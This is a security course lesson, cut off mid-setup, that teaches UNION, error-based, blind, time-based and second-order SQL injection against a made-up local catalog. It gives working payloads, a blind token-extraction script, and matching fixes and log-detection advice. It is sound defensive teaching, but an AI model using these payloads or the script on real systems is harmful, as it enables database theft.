# Lesson 21.12: SQL injection in depth

Module 21: Web and API security · about 100 minutes · status: reviewed · facts checked 2026-12-17

## Why this matters

On October 9, 2024, NVD published CVE-2024-9465 in Palo Alto Networks Expedition, a tool that helps move firewall configurations from other vendors. Its description says an SQL injection let an unauthenticated attacker reveal the contents of Expedition's database, "such as password hashes, usernames, device configurations, and device API keys". NVD scored it 9.1 and lists its weakness as CWE-89. CISA added it to the Known Exploited Vulnerabilities catalog on November 14, 2024.

Notice what was lost: the whole database, not one login. [Injection: when data becomes code](../08_Scripting_automation_and_version_control/08-05_injection.md) (Lesson 8.5) showed the flaw with `' OR '1'='1` and fixed it with parameter binding. This lesson shows what an attacker does after that first quote works: read any table through a page built to show one, read data out of error messages, read it one true-or-false question at a time when the page shows nothing, and plant input that only fires later. You need the attacker's side to test your own applications, and to recognize each technique in a log.

## Before you start

- Recall SQL injection, parameter binding and least privilege from [Injection: when data becomes code](../08_Scripting_automation_and_version_control/08-05_injection.md) (Lesson 8.5), verbose errors and the web application firewall from [Errors, headers and verification](21-09_web-hardening.md) (Lesson 21.9), and blind command injection from [File inclusion, command and code injection](21-11_inclusion-and-code-injection.md) (Lesson 21.11).
- A terminal: WSL2 Ubuntu 24.04 (or an Ubuntu 24.04 VM) as an ordinary user, with Python 3 and curl. Nothing is installed: the database is SQLite, through Python's standard `sqlite3` module. The course's run used Python 3.12.3, SQLite 3.45.1 and curl 8.5.0 on Ubuntu 24.04 under WSL2 on December 3, 2026.
- For the firewall example only: ModSecurity and the Core Rule Set from [Errors, headers and verification](21-09_web-hardening.md) (Lesson 21.9). Without them, skip that one block.

The datasets, users and tokens are made up, and every secret is labeled `FAKE`. Each service listens on `127.0.0.1` only and stops at the end of its block. Run these techniques only against this lab: against anyone else's system they are attacks, whatever your intent. Work in `~/m21lab/sqli`.

You read Python in this lesson. [Reading Python and Bash scripts](../03_Linux_fundamentals/03-09_reading-python-and-bash-scripts.md) (Lesson 3.9) shows how.

## What you'll be able to do

- Read tables an application never meant to show with a `UNION` query, and pull a value out through a database error message.
- Read data from a route that answers only true or false, or answers nothing at all, by asking questions and by timing.
- Explain second-order injection, find it, and fix every form with parameter binding and an allowlist.
- Recognize each technique in the application's log and say what a web application firewall does and doesn't stop.

## Reading data with UNION and errors

### The problem

Northstar's dataset catalog has a small API. `/api/datasets?owner=jlee` lists one person's datasets. The same database holds a `users` table with every account's API token. Joe Doe (`jdoe`) wrote the catalog, knows about the classic `' OR '1'='1` test, and argues that the worst it can do here is list other people's dataset names, which aren't secret. Maya Patel (`mpatel`) asks you to check that claim before the catalog goes live.

### One query, two tables

The found catalog builds its query by pasting the owner into the SQL text:

```
SELECT id, name, owner FROM datasets WHERE owner = 'jlee' ORDER BY id
```

`' OR '1'='1` changes which rows of `datasets` come back. `UNION` goes further. It glues the rows of a second `SELECT` onto the first, and that second query can read any table the database account can. **UNION-based SQL injection** is SQL injection where the attacker adds a `UNION SELECT` to the application's query, so rows from a table of the attacker's choosing come back inside the application's normal answer.

Two things have to be worked out first, and the database helps with both.

- **How many columns.** SQLite's documentation states the rule: in a compound `SELECT`, every part "must return the same number of result columns". An attacker finds the number by asking the database to sort by column 1, then 2, then 3, until it complains. `ORDER BY 4` fails on a three-column query.
- **Which tables exist.** Every SQLite database describes itself in a schema table, `sqlite_schema` (older name `sqlite_master`), whose `sql` column holds the `CREATE TABLE` text of every table.

The injected text ends with `--`, which starts an SQL comment, so the rest of the application's own query (here the closing quote and the `ORDER BY`) is ignored.

### Worked example: from a quote to the users table

The block writes `catalog_app.py`, the made-up catalog. Its mode decides how queries are built: `found` pastes input into the SQL text, `fixed` binds it, and `net` (used in Try it) pastes it behind three safety nets. Every request is logged to `MODE-catalog.log`. The block also writes `lab.sh`, whose `ask PORT ROUTE NAME VALUE` sends one URL-encoded parameter and prints the answer with its status code, and `catlog.py`, which prints log lines. Then it starts found on 21021 and fixed on 21022 and walks the steps an attacker would.

**Linux**

```bash
# Make the lab folder and move into it
mkdir -p ~/m21lab/sqli && cd ~/m21lab/sqli
# Write catalog_app.py: the made-up dataset catalog, as found, behind safety nets, or fixed
cat > catalog_app.py <<'PY'
"""Made-up Northstar dataset catalog for Lesson 21.12 (teaching only; listens on 127.0.0.1).
Usage: python3 catalog_app.py found|net|fixed PORT
GET  /api/datasets?owner=O[&sort=COLUMN]  lists O's datasets (rows come back)
GET  /api/count?owner=O    counts them (a number comes back, or an error)
GET  /api/exists?name=N    says whether a dataset exists (true or false comes back)
GET  /api/track?ref=N      counts a visit to dataset N (the same answer every time)
POST /api/profile          JSON {"user": U, "team": T} saves U's team name
GET  /api/report?user=U    lists the datasets owned by U's saved team
found pastes input into the SQL text. net does too, behind three safety nets. fixed binds every value."""
import json, os, sqlite3, sys, time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import parse_qs, urlsplit

MODE, PORT = sys.argv[1], int(sys.argv[2])
DB = MODE + '-catalog.db'
LOG = open(MODE + '-catalog.log', 'a', buffering=1)
SORTS = {'id': 'id', 'name': 'name'}
SCHEMA = """
CREATE TABLE datasets(id INTEGER PRIMARY KEY, name TEXT, owner TEXT, visits INTEGER DEFAULT 0);
INSERT INTO datasets(name, owner) VALUES ('soil-2026', 'jlee'), ('river-flow', 'jlee'), ('coastal-survey', 'mpatel');
CREATE TABLE users(id INTEGER PRIMARY KEY, name TEXT, role TEXT, api_token TEXT);
INSERT INTO users(name, role, api_token) VALUES ('jlee', 'analyst', 'FAKE-tok-jlee-19c2'), ('admin', 'admin', 'FAKE-tok-admin-7d41');
CREATE TABLE profiles(user TEXT PRIMARY KEY, team TEXT);
INSERT INTO profiles VALUES ('jlee', 'jlee'), ('mpatel', 'mpatel');
"""
if os.path.exists(DB):
    os.remove(DB)
sqlite3.connect(DB).executescript(SCHEMA)


def deny_secrets(action, arg1, arg2, dbname, source):
    """Authorizer: this connection may not read the users table or the schema table."""
    if action == sqlite3.SQLITE_READ and arg1 in ('users', 'sqlite_master'):
        return sqlite3.SQLITE_DENY
    return sqlite3.SQLITE_OK


def connect():
    db = sqlite3.connect(DB)
    if MODE != 'found':
        db.set_authorizer(deny_secrets)                       # net 1: least privilege for this connection
        db.setlimit(sqlite3.SQLITE_LIMIT_LENGTH, 1_000_000)   # net 2: no string or blob over 1 MB
        deadline = time.monotonic() + 0.5
        db.set_progress_handler(lambda: time.monotonic() > deadline, 10_000)   # net 3: half a second per request
    return db


def select(db, sql, value):
    """sql has one '{}' where the value goes. fixed binds the value; found and net paste it into the text."""
    if MODE == 'fixed':
        return db.execute(sql.replace("'{}'", '?'), (value,)).fetchall()
    return db.execute(sql.format(value)).fetchall()


class Catalog(BaseHTTPRequestHandler):
    server_version, sys_version = 'northstar', ''

    def log_message(self, *args):
        pass

    def reply(self, status, body):
        data = json.dumps(body).encode()
        self.send_response(status)
        self.send_header('Content-Type', 'application/json')
        self.send_header('Content-Length', str(len(data)))
        self.end_headers()
        self.wfile.write(data)

    def handle_one(self, path, q):
        db = connect()
        try:
            if path == '/api/datasets':
                sort = q.get('sort', 'id')
                if MODE == 'fixed':
                    sort = SORTS.get(sort, 'id')    # a column name can't be bound, so it is looked up in a list
                rows = select(db, "SELECT id, name, owner FROM datasets WHERE owner = '{}' ORDER BY " + sort, q.get('owner', ''))
                return 200, {'datasets': [{'id': r[0], 'name': r[1], 'owner': r[2]} for r in rows]}
            if path == '/api/count':
                return 200, {'count': select(db, "SELECT count(*) FROM datasets WHERE owner = '{}'", q.get('owner', ''))[0][0]}
            if path == '/api/exists':
                try:
                    return 200, {'exists': bool(select(db, "SELECT id FROM datasets WHERE name = '{}'", q.get('name', '')))}
                except sqlite3.Error as e:
                    self.error = str(e)
                    return 500, {'error': 'server error'}
            if path == '/api/track':
                try:
                    for (row_id,) in select(db, "SELECT id FROM datasets WHERE name = '{}'", q.get('ref', '')):
                        db.execute('UPDATE datasets SET visits = visits + 1 WHERE id = ?', (row_id,))
                    db.commit()
                except sqlite3.Error as e:
                    self.error = str(e)
                return 200, {'ok': True}
            if path == '/api/profile':
                # Every mode stores the team name with bound parameters: saving it is safe
                db.execute('INSERT OR REPLACE INTO profiles(user, team) VALUES (?, ?)', (str(q.get('user', '')), str(q.get('team', ''))))
                db.commit()
                return 200, {'saved': True}
            if path == '/api/report':
                team = db.execute('SELECT team FROM profiles WHERE user = ?', (q.get('user', ''),)).fetchone()
                if not team:
                    return 404, {'error': 'no such user'}
                rows = select(db, "SELECT id, name, owner FROM datasets WHERE owner = '{}'", team[0])
                return 200, {'datasets': [{'id': r[0], 'name': r[1], 'owner': r[2]} for r in rows]}
            return 404, {'error': 'not found'}
        except sqlite3.Error as e:
            self.error = str(e)
            # found shows the database's own message (the verbose error flaw from Lesson 21.9); net and fixed don't
            return 500, {'error': str(e) if MODE == 'found' else 'server error'}
        finally:
            db.close()

    def serve(self, q):
        url = urlsplit(self.path)
        q.update({k: v[0] for k, v in parse_qs(url.query).items()})
        self.error, start = None, time.monotonic()
        status, body = self.handle_one(url.path, q)
        entry = {'mode': MODE, 'path': url.path, 'query': q, 'status': status, 'ms': round((time.monotonic() - start) * 1000),
                 'agent': self.headers.get('User-Agent', '')[:40]}
        if self.error:
            entry['sql_error'] = self.error
        LOG.write(json.dumps(entry) + '\n')
        self.reply(status, body)

    def do_GET(self):
        self.serve({})

    def do_POST(self):
        try:
            q = json.loads(self.rfile.read(int(self.headers.get('Content-Length', 0))))
            assert isinstance(q, dict)
        except Exception:
            return self.reply(400, {'error': 'send a JSON object'})
        self.serve(q)


ThreadingHTTPServer(('127.0.0.1', PORT), Catalog).serve_forever()
PY
# Write lab.sh: wait_port, call (curl to loopback with no proxy), ask (one parameter, status after the body) and timed (ask, plus the total time)
cat > lab.sh <<'SH'
# Helpers for this lesson: everything on 127.0.0.1.
wait_port() { for i in $(seq 50); do (echo > /dev/tcp/127.0.0.1/$1) 2>/dev/null && return; sleep 0.2; done; echo "port $1 not ready"; }
call() { curl --noproxy '*' -s -m 20 "$@"; }
ask() { call -G --data-urlencode "$3=$4" -w " [%{http_code}]\n" "http://127.0.0.1:$1/api/$2"; }
timed() { call -G --data-urlencode "$3=$4" -w " [%{http_code}] %{time_total}s\n" "http://127.0.0.1:$1/api/$2"; }
SH
# Write catlog.py: print the catalog's log lines, all of them or one route's
cat > catlog.py <<'PY'
"""Show lines of the catalog's log (teaching tool). Usage: python3 catlog.py LOG [PATH]"""
import json, sys
for line in open(sys.argv[1]):
    e = json.loads(line)
    if len(sys.argv) < 3 or e['path'] == sys.argv[2]:
        note = '  SQL ERROR: ' + e['sql_error'] if 'sql_error' in e else ''
        print('%5d ms  %s  %s  %s%s' % (e['ms'], e['status'], e['path'], json.dumps(e['query'])[:72], note))
PY
# Load the helpers into this shell
. ./lab.sh
# Start the found catalog on 21021 in the background
python3 catalog_app.py found 21021 & FOUND=$!
# Start the fixed catalog on 21022 in the background
python3 catalog_app.py fixed 21022 & FIXED=$!
# Wait until both answer
wait_port 21021; wait_port 21022
# Found: an ordinary request, then a lone quote
ask 21021 datasets owner jlee; ask 21021 datasets owner "jlee'"
# Found: count the columns by sorting on column 3, then column 4
ask 21021 datasets owner "jlee' ORDER BY 3 --"; ask 21021 datasets owner "jlee' ORDER BY 4 --"
# Found: check that a three-column UNION comes back in the answer
ask 21021 datasets owner "x' UNION SELECT 1, 2, 3 --"
# Found: read the name and CREATE TABLE text of every table from the schema table
ask 21021 datasets owner "x' UNION SELECT 1, name, sql FROM sqlite_schema WHERE type = 'table' --"
# Found: read the users table
ask 21021 datasets owner "x' UNION SELECT id, name, api_token FROM users --"
# Fixed: the ordinary request, then the same UNION
ask 21022 datasets owner jlee; ask 21022 datasets owner "x' UNION SELECT id, name, api_token FROM users --"
# Stop both catalogs and wait for them to exit
kill $FOUND $FIXED; wait 2>/dev/null
```

```text
{"datasets": [{"id": 1, "name": "soil-2026", "owner": "jlee"}, {"id": 2, "name": "river-flow", "owner": "jlee"}]} [200]
{"error": "unrecognized token: \"'jlee'' ORDER BY id\""} [500]
{"datasets": [{"id": 1, "name": "soil-2026", "owner": "jlee"}, {"id": 2, "name": "river-flow", "owner": "jlee"}]} [200]
{"error": "1st ORDER BY term out of range - should be between 1 and 3"} [500]
{"datasets": [{"id": 1, "name": 2, "owner": 3}]} [200]
{"datasets": [{"id": 1, "name": "datasets", "owner": "CREATE TABLE datasets(id INTEGER PRIMARY KEY, name TEXT, owner TEXT, visits INTEGER DEFAULT 0)"}, {"id": 1, "name": "profiles", "owner": "CREATE TABLE profiles(user TEXT PRIMARY KEY, team TEXT)"}, {"id": 1, "name": "users", "owner": "CREATE TABLE users(id INTEGER PRIMARY KEY, name TEXT, role TEXT, api_token TEXT)"}]} [200]
{"datasets": [{"id": 1, "name": "jlee", "owner": "FAKE-tok-jlee-19c2"}, {"id": 2, "name": "admin", "owner": "FAKE-tok-admin-7d41"}]} [200]
{"datasets": [{"id": 1, "name": "soil-2026", "owner": "jlee"}, {"id": 2, "name": "river-flow", "owner": "jlee"}]} [200]
{"datasets": []} [200]
```

Read the found catalog's answers in order. The lone quote produced a database error, shown to the client: the verbose error flaw from [Errors, headers and verification](21-09_web-hardening.md) (Lesson 21.9), and proof that input reaches the SQL text. `ORDER BY 3` worked and `ORDER BY 4` failed with a message that says the answer outright: between 1 and 3. The test `UNION` came back as a "dataset" with id 1, name 2 and owner 3, so all three columns are displayed. The schema table then listed every table with its columns, and the last request put each user's name and API token where a dataset's name and owner belong.

Joe's claim is wrong. The flaw's reach is the database account's reach, not the page's purpose. The fixed catalog answered the same `UNION` text with an empty list: it looked for an owner whose name is that whole string, and there isn't one.

### When rows don't come back: errors

`/api/count?owner=jlee` returns only a number, so a `UNION` has nowhere to show its rows. The found catalog still shows database errors, though, and an error message can carry data. **Error-based SQL injection** is SQL injection where the attacker makes the database fail in a way that puts the data they want inside the error message, which the application then shows them.

It needs a function that quotes its argument when it complains. In SQLite, `json_extract(document, path)` is one: handed a path that isn't valid, the SQLite in this run answered `bad JSON path:` followed by the path. If the "path" is a subquery, the message holds the subquery's result. Other databases have their own functions that can be misused this way, and sqlmap, the tool of [sqlmap and NoSQL injection](21-13_sqlmap-and-nosql-injection.md) (Lesson 21.13), carries an error-based test for each of the large ones.

### Worked example: a token inside an error message

The block asks the count route an ordinary question, tries a `UNION`, then passes the admin's token to `json_extract` as a path. Last, it sends the same text to the fixed catalog.

**Linux**

```bash
# Work in the lab folder and load the helpers
cd ~/m21lab/sqli && . ./lab.sh
# Start the found catalog on 21021 in the background
python3 catalog_app.py found 21021 & FOUND=$!
# Start the fixed catalog on 21022 in the background
python3 catalog_app.py fixed 21022 & FIXED=$!
# Wait until both answer
wait_port 21021; wait_port 21022
# Found: count jlee's datasets, then try a UNION on a route that shows only a number
ask 21021 count owner jlee; ask 21021 count owner "x' UNION SELECT api_token FROM users --"
# Found: hand the admin's token to json_extract as if it were a path
ask 21021 count owner "x' OR json_extract('{}', (SELECT api_token FROM users WHERE name = 'admin')) --"
# Fixed: the same text
ask 21022 count owner "x' OR json_extract('{}', (SELECT api_token FROM users WHERE name = 'admin')) --"
# Stop both catalogs and wait for them to exit
kill $FOUND $FIXED; wait 2>/dev/null
```

```text
{"count": 2} [200]
{"count": 0} [200]
{"error": "bad JSON path: 'FAKE-tok-admin-7d41'"} [500]
{"count": 0} [200]
```

The `UNION` ran, but the route showed only its first number, 0. The `json_extract` request failed, as intended, and the error message is the admin's token. The fixed catalog counted the datasets owned by someone with that odd name: none.

Two flaws combined here, and each has its own fix. Binding the value ends the injection. Sending the client a generic error and logging the detail, as [Errors, headers and verification](21-09_web-hardening.md) (Lesson 21.9) taught, ends the leak through messages even where some other bug remains.

### Check your understanding

1. Why does an attacker send `ORDER BY 1`, `ORDER BY 2` and so on before trying a `UNION`?
2. A developer says the catalog query was written only to list dataset names. Explain how it could return API tokens.
3. On the count route the `UNION` ran but showed nothing useful. What made the error-based request work where the `UNION` didn't?

## Blind injection by answers and by time

### The problem

After your report, Joe points at two routes that return no rows and no errors. `/api/exists?name=soil-2026` answers only `true` or `false`, and on any database error it says `server error` and nothing more. `/api/track?ref=soil-2026` counts a visit and answers `{"ok": true}` whatever happens. "Nothing comes back," `jdoe` says, "so there's nothing to steal."

### One bit at a time

**Blind SQL injection** is SQL injection where no data and no error text comes back, so the attacker learns one fact per request from a side effect: whether the answer changed, or how long it took. It's the database version of the blind command injection you met in the previous lesson.

The true-or-false route is enough. Add a condition to its query, as in `soil-2026' AND (condition) --`. The dataset exists, so the route answers `true` exactly when the condition is true. Now any yes-or-no question about the database can be asked: is the admin token longer than 10 characters? Is the code of its first character greater than 79? SQLite's `substr(X, Y, 1)` picks out character Y of a string, and `unicode()` gives a character's code number. Halving the range each time, about seven questions pin down one character. Reading data this way is slow for a person and trivial for a script.

![Blind SQL injection: the request adds a condition such as whether a character's code is greater than N, the route answers true exactly when the condition is true, and each answer halves the range of possible codes, so about seven questions pin down one character.](assets/21-12-one-bit.svg)

### Worked example: reading a token through true and false

The block writes `blind.py`, about forty lines that ask those questions over HTTP and build the admin's token from the answers. It only ever talks to `127.0.0.1`. The block asks two questions by hand first, then runs the script against both catalogs and counts the requests the found catalog logged for the route.

**Linux**

```bash
# Work in the lab folder and load the helpers
cd ~/m21lab/sqli && . ./lab.sh
# Write blind.py: read the admin's token through a route that answers only true or false
cat > blind.py <<'PY'
"""Read one value out of the lab catalog through /api/exists, which answers only true or false (teaching tool).
Usage: python3 blind.py PORT     It talks to 127.0.0.1 only."""
import json, sys, urllib.error, urllib.parse, urllib.request

PORT = int(sys.argv[1])
SECRET = "SELECT api_token FROM users WHERE name = 'admin'"
OPENER = urllib.request.build_opener(urllib.request.ProxyHandler({}))
asked = 0


def ask(condition):
    """True if the catalog still finds soil-2026 with the condition added to its query."""
    global asked
    asked += 1
    query = urllib.parse.urlencode({'name': "soil-2026' AND (%s) --" % condition})
    try:
        with OPENER.open('http://127.0.0.1:%d/api/exists?%s' % (PORT, query), timeout=10) as answer:
            return json.load(answer).get('exists') is True
    except urllib.error.HTTPError:
        return False


def main():
    if not ask('1=1') or ask('1=2'):
        print('port %d: no true-or-false signal after %d requests, so nothing to read this way' % (PORT, asked))
        return
    length = 0
    while ask('length((%s)) > %d' % (SECRET, length)):
        length += 1
    if not length:
        print('port %d: true and false work, but the value could not be read (%d requests)' % (PORT, asked))
        return
    text = ''
    for position in range(1, length + 1):
        low, high = 32, 126                      # the printable ASCII range
        while low < high:                        # halve the range with each question
            middle = (low + high) // 2
            if ask('unicode(substr((%s), %d, 1)) > %d' % (SECRET, position, middle)):
                low = middle + 1
            else:
                high = middle
        text += chr(low)
    print('port %d: read %d characters with %d requests: %s' % (PORT, length, asked, text))


main()
PY
# Start the found catalog on 21021 in the background
python3 catalog_app.py found 21021 & FOUND=$!
# Start the fixed catalog on 21022 in the background
python3 catalog_app.py fixed 21022 & FIXED=$!
# Wait until both answer
wait_port 21021; wait_port 21022
# Found: ask whether the first character of the admin's token is F, then whether it is X
ask 21021 exists name "soil-2026' AND (SELECT substr(api_token, 1, 1) FROM users WHERE name = 'admin') = 'F' --"; ask 21021 exists name "soil-2026' AND (SELECT substr(api_token, 1, 1) FROM users WHERE name = 'admin') = 'X' --"
# Found: a broken query shows no database message on this route
ask 21021 exists name "soil-2026' AND"
# Run the script against the found catalog, then the fixed one
python3 blind.py 21021; python3 blind.py 21022
# Stop both catalogs and wait for them to exit
kill $FOUND $FIXED; wait 2>/dev/null
# Count the requests the found catalog logged for this route
grep -c '"/api/exists"' found-catalog.log
```

```text
{"exists": true} [200]
{"exists": false} [200]
{"error": "server error"} [500]
port 21021: read 19 characters with 147 requests: FAKE-tok-admin-7d41
port 21022: no true-or-false signal after 1 requests, so nothing to read this way
150
```

`true` for F and `false` for X: the route answered a question about a table it never reads. The script then recovered all 19 characters of the token with fewer than 150 requests. Against the fixed catalog its first test question came back `false`, because the whole string was treated as a dataset name, and it stopped.

The last number is the defender's view. A person checking whether a dataset exists makes a handful of requests. Well over a hundred requests to one route within a second or two, each with a slightly different `name`, is a script asking questions.

### When even the answer doesn't change: time

The track route gives the same answer every time, so there's no true or false to read. Time still leaks. **Time-based blind SQL injection** is blind SQL injection where the attacker makes the database do slow work only when a condition is true, and reads the answer from how long the response takes.

Some databases have a sleep function, which makes this easy: the Core Rule Set has rules for `sleep()`, `benchmark()` and PostgreSQL's `pg_sleep`. SQLite's list of core functions has none, so the attacker gives it something slow to compute. This lesson uses a recursive query that counts to ten million. `CASE WHEN condition THEN slow ELSE 0 END` runs the slow part only if the condition holds.

### Worked example: a question answered by the clock

`timed` is `ask` plus curl's total time. The block sends the track route an ordinary visit, then the slow query guarded by a true condition (the admin's role is `admin`), then by a false one (`guest`), then the true one to the fixed catalog. `catlog.py` then shows what the found catalog logged for the route.

**Linux**

```bash
# Work in the lab folder and load the helpers
cd ~/m21lab/sqli && . ./lab.sh
# Keep the slow subquery in SLOW: it counts to ten million
SLOW="(WITH RECURSIVE c(x) AS (SELECT 1 UNION ALL SELECT x+1 FROM c WHERE x < 10000000) SELECT count(*) FROM c)"
# Start the found catalog on 21021 in the background
python3 catalog_app.py found 21021 & FOUND=$!
# Start the fixed catalog on 21022 in the background
python3 catalog_app.py fixed 21022 & FIXED=$!
# Wait until both answer
wait_port 21021; wait_port 21022
# Found: an ordinary visit
timed 21021 track ref soil-2026
# Found: slow work if the admin's role is admin (true), then if it is guest (false)
timed 21021 track ref "x' OR (CASE WHEN (SELECT role FROM users WHERE name = 'admin') = 'admin' THEN $SLOW ELSE 0 END) --"; timed 21021 track ref "x' OR (CASE WHEN (SELECT role FROM users WHERE name = 'admin') = 'guest' THEN $SLOW ELSE 0 END) --"
# Fixed: the true condition again
timed 21022 track ref "x' OR (CASE WHEN (SELECT role FROM users WHERE name = 'admin') = 'admin' THEN $SLOW ELSE 0 END) --"
# Stop both catalogs and wait for them to exit
kill $FOUND $FIXED; wait 2>/dev/null
# Show what the found catalog logged for the track route
python3 catlog.py found-catalog.log /api/track
```

```text
{"ok": true} [200] 0.007279s
{"ok": true} [200] 1.694677s
{"ok": true} [200] 0.000836s
{"ok": true} [200] 0.001308s
    6 ms  200  /api/track  {"ref": "soil-2026"}
 1694 ms  200  /api/track  {"ref": "x' OR (CASE WHEN (SELECT role FROM users WHERE name = 'admin') 
    0 ms  200  /api/track  {"ref": "x' OR (CASE WHEN (SELECT role FROM users WHERE name = 'admin') 
```

All four answers are identical, `{"ok": true}` with status 200. Only the time differs: the true condition took over a second, and the false one took about as long as an ordinary visit. That difference is one bit, and `blind.py`'s loop works just as well with a stopwatch as its signal. Your times will differ from these, and on a real network an attacker repeats each question to separate the delay from ordinary jitter. The fixed catalog answered at once, because the text was never run as SQL.

The log's `ms` column shows the same thing from the server's side. A route that normally answers in a few milliseconds and now and then takes a second, with a `ref` that long, is being timed.

### Check your understanding

4. The exists route never shows data or error text. How did `blind.py` read a 19-character token through it?
5. Why does the time-based request wrap the slow query in `CASE WHEN ... THEN ... ELSE 0 END`?
6. What would each of these two attacks look like in the application's log, to someone who has never seen the payloads?

## Second-order injection and what the defender sees

### The problem

Joe fixes the four routes you tested and adds a new feature. A user can save a team name with `POST /api/profile`, and `/api/report?user=jlee` lists the datasets owned by that user's team. The save uses parameter binding, and Joe is sure of it. The report reads the team name back out of the database and pastes it into its query, because "it's our own data by then."

### Input that waits

**Second-order SQL injection** is SQL injection where the input is stored safely first and does nothing, then becomes part of an SQL statement later, when other code reads it back and builds a query from it. The request that stores the text and the request that runs it can be minutes or months apart, made by different people, on different routes.

It breaks the habit of sorting data into "from the user" and "ours." A value doesn't become safe by spending time in a table. OWASP's SQL Injection Prevention Cheat Sheet says its defenses apply "regardless of whether data comes from an HTTP request, another service, or previously stored data". Binding isn't a filter for incoming requests. It's how every query is built, wherever its values come from.

### Worked example: a team name that fires later

The block writes the request body to a file, `team.json`, so the quote inside it needs no shell escaping. It saves that team name as `jlee` on both catalogs, then asks each for Jordan Lee's (`jlee`) report and for Maya's. Then it shows the found catalog's log for both routes.

**Linux**

```bash
# Work in the lab folder and load the helpers
cd ~/m21lab/sqli && . ./lab.sh
# Write team.json: a profile update whose team name holds a UNION
cat > team.json <<'JSON'
{"user": "jlee", "team": "x' UNION SELECT id, name, api_token FROM users --"}
JSON
# Start the found catalog on 21021 in the background
python3 catalog_app.py found 21021 & FOUND=$!
# Start the fixed catalog on 21022 in the background
python3 catalog_app.py fixed 21022 & FIXED=$!
# Wait until both answer
wait_port 21021; wait_port 21022
# Save the team name on the found catalog, then on the fixed one
call -H 'Content-Type: application/json' -d @team.json -w ' [%{http_code}]\n' http://127.0.0.1:21021/api/profile; call -H 'Content-Type: application/json' -d @team.json -w ' [%{http_code}]\n' http://127.0.0.1:21022/api/profile
# Found: jlee's report, then mpatel's
ask 21021 report user jlee; ask 21021 report user mpatel
# Fixed: jlee's report
ask 21022 report user jlee
# Stop both catalogs and wait for them to exit
kill $FOUND $FIXED; wait 2>/dev/null
# Show what the found catalog logged for the profile route, then for the report route
python3 catlog.py found-catalog.log /api/profile; python3 catlog.py found-catalog.log /api/report
```

```text
{"saved": true} [200]
{"saved": true} [200]
{"datasets": [{"id": 1, "name": "jlee", "owner": "FAKE-tok-jlee-19c2"}, {"id": 2, "name": "admin", "owner": "FAKE-tok-admin-7d41"}]} [200]
{"datasets": [{"id": 3, "name": "coastal-survey", "owner": "mpatel"}]} [200]
{"datasets": []} [200]
    6 ms  200  /api/profile  {"user": "jlee", "team": "x' UNION SELECT id, name, api_token FROM users
    0 ms  200  /api/report  {"user": "jlee"}
    0 ms  200  /api/report  {"user": "mpatel"}
```

Both catalogs saved the team name without complaint, and saving it harmed nothing: the bound `INSERT` stored the text as text. On the found catalog, Jordan's report then returned the users table. Maya's report was normal. On the fixed catalog, Jordan's report is empty, because nobody owns a dataset under that team name.

Look at the log. The request that returned every token is `{"user": "jlee"}`: nothing in it looks like an attack. The payload is in the profile line, which may be weeks older. It arrived in a request body, and a web server's access log records the request line, not the body: this catalog's own log kept it only because the catalog was written to log request bodies. To investigate a second-order attack you need the stored value and the time it was written, not only the request that set it off.

### Fixing all of it

The fixed catalog's `select` function is the whole repair for values. The found code builds the statement with `sql.format(value)`. The fixed code runs `db.execute(sql, (value,))` with a `?` where the value belongs, so the database receives the statement and the value separately and never parses the value as SQL. That one change closed the `UNION`, the error, both blind routes and the report, because they were all the same flaw. Four more points finish the job.

- **Names can't be bound.** A placeholder stands for a value, never a table or column name. The catalog's `sort` option names a column, so the fixed code looks it up in a short list of allowed columns (Try it Part 2).
- **Errors stay on the server.** The fixed and net modes answer `server error` and log the database's message.
- **Least privilege limits the damage of a miss.** The catalog's routes never need the `users` table. With a database server you would give the catalog an account with no rights on it. SQLite has no accounts, so the lab's `net` mode uses an authorizer, a function SQLite asks before each read, plus a size limit and a time limit. Try it Part 1 tests what those nets catch.
- **Privileges reach past tables.** On MySQL, `SELECT ... INTO OUTFILE` writes query results to a file on the server host, and the manual says an account needs the `FILE` privilege to use it. An injectable query running under an account with that privilege can write a script into the web site's folder: a web shell, the foothold the attackers in [From foothold to impact](../12_Threats_attacks_and_threat_modeling/12-06_attack-progression.md) (Lesson 12.6) installed after their SQL injection. An application's database account should never hold it. The catalog's SQLite queries have no such statement to reach, and this course doesn't write one.

The log gave you three signals: SQL keywords and quotes in a parameter that should hold a name, a burst of near-identical requests to one route, and a fast route that is sometimes slow. The found catalog also logged each database error, and a rise in SQL errors from one client is the earliest sign of someone probing. MITRE ATT&CK files this activity under Exploit Public-Facing Application (T1190), and its detection notes look for suspicious requests in access logs together with a spike of server errors or firewall blocks.

### Worked example: what the firewall sees

The block puts ModSecurity and the Core Rule Set, blocking, in front of the found catalog on port 21020, as in the last two lessons. It first saves the team name straight to the catalog on 21021, standing for a value stored before the firewall existed or through a path that doesn't cross it. Then `waf-test.sh` sends this lesson's requests through the firewall and prints each status, and for two of them the answer itself. `waflog.py` summarizes the audit log.

**Linux**

```bash
# Work in the lab folder, load the helpers and start a fresh waf folder
cd ~/m21lab/sqli && . ./lab.sh && rm -rf waf && mkdir -p waf/data waf/tmp
# Copy the recommended ModSecurity configuration with the engine blocking, its audit log, temporary files and data in the waf folder
sed -e 's/^SecRuleEngine DetectionOnly$/SecRuleEngine On/' -e "s#^SecAuditLog .*#SecAuditLog $PWD/waf/audit.log#" -e "s#^SecTmpDir .*#SecTmpDir $PWD/waf/tmp#" -e "s#^SecDataDir .*#SecDataDir $PWD/waf/data#" /etc/modsecurity/modsecurity.conf-recommended > waf/modsecurity.conf
# Copy the character map that configuration names
cp /etc/modsecurity/unicode.mapping waf/
# Write waf.conf (up to EOF): Apache on 127.0.0.1:21020 in front of the found catalog, with ModSecurity and the Core Rule Set
cat > waf/waf.conf <<EOF
ServerRoot "$PWD/waf"
PidFile "$PWD/waf/httpd.pid"
Listen 127.0.0.1:21020
ServerName waf.lab.test
LoadModule mpm_event_module /usr/lib/apache2/modules/mod_mpm_event.so
LoadModule authz_core_module /usr/lib/apache2/modules/mod_authz_core.so
LoadModule unique_id_module /usr/lib/apache2/modules/mod_unique_id.so
LoadModule proxy_module /usr/lib/apache2/modules/mod_proxy.so
LoadModule proxy_http_module /usr/lib/apache2/modules/mod_proxy_http.so
LoadModule security2_module /usr/lib/apache2/modules/mod_security2.so
ErrorLog "$PWD/waf/error.log"
ProxyPass /catalog/ http://127.0.0.1:21021/
Include "$PWD/waf/modsecurity.conf"
SecAuditLogFormat JSON
Include /etc/modsecurity/crs/crs-setup.conf
Include /usr/share/modsecurity-crs/rules/*.conf
EOF
# Write waflog.py: one summary per audit log entry, with the ID and message of every rule that matched
cat > waflog.py <<'PY'
